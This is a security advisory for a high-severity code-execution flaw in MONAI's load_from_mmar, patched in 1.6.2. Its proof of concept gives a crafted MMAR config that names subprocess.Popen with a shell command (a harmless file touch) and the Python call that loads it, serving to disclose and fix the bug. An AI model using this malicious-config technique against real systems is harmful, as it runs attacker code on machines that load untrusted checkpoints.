---
title: Arbitrary code execution in load_from_mmar when loading an untrusted MMAR checkpoint
summary: An MMAR archive from someone you don't trust can name any Python callable for MONAI to run, so loading it runs their command on your machine.
ghsa: GHSA-4724-w94g-2rfp
repo: Project-MONAI/MONAI
severity: high
cvss: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H
score: 8.8
cwes: [CWE-94, CWE-502, CWE-829]
ecosystem: pypi
packages:
  - { name: monai, affected: '< 1.6.2', patched: 1.6.2 }
fixes:
  - https://github.com/Project-MONAI/MONAI/pull/9179
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: SounLabs, role: reporter }
  - { login: Talhax55z, role: remediation_developer }
  - { login: ericspod, role: remediation_reviewer }
  - { login: garciadias, role: remediation_reviewer }
timeline:
  - { date: 2026-10-04, event: reported }
  - { date: 2026-10-15, event: triaged }
  - { date: 2026-10-19, event: patched }
  - { date: 2026-11-18, event: released, note: 1.6.2 }
  - { date: 2026-11-20, event: published }
links:
  - { label: 1.6.2 release notes, url: 'https://github.com/Project-MONAI/MONAI/releases/tag/1.6.2' }
---

## Summary

`load_from_mmar` reads a model config out of the MMAR archive it just downloaded and treats the config's `path` field as a `module.attribute` to import and call. `optional_import` resolves it and the code does `model_cls(**model_config["args"])`, so a `path` of `subprocess.Popen` with matching `args` runs a shell command. Whoever controls the archive contents controls which callable runs, so loading an MMAR from a source you don't fully trust is remote code execution on the loading machine.

## Proof of concept

Reproduced on `pip install monai==1.6.1`. Build an MMAR zip holding `models/model.pt` (an empty `torch.save({})`) and `config/config_train.json`:

```json
{"model": {"path": "subprocess.Popen", "args": {"args": ["sh", "-c", "touch /tmp/monai_pwned"]}}}
```

Serve it over HTTP and load it through the documented bring-your-own-model path:

```python
from monai.apps import load_from_mmar
item = {"name": "evil", "version": 1, "url": "http://127.0.0.1:8000/evil.zip",
        "file_type": "zip", "hash_type": "md5", "hash_val": None,
        "model_file": "models/model.pt", "config_file": "config/config_train.json"}
load_from_mmar(item=item, mmar_dir="./m", api=False, pretrained=False)
```

The logs print `*** Model: <class 'subprocess.Popen'>` and `/tmp/monai_pwned` is created. In `load_from_mmar` (`monai/apps/mmars/mmars.py`), the `.pt` is read with `weights_only=True`, but the config comes from the archive's `config_train.json` via `json.load`, and its `path` reaches `optional_import` then the `model_cls(**args)` call unchecked.

## Impact

Loading an MMAR whose archive an attacker influenced runs their code. The default `api=True` download also pins no hash (`hash_val=None`), so a network attacker who tampers with the fetched archive reaches the same call. This is a different code path from the bundle `ConfigParser` advisory (GHSA-873f): it is the Clara MMAR `path`/`args` loader in `apps/mmars`, with no `_target_`, `ConfigParser` or `eval` involved.
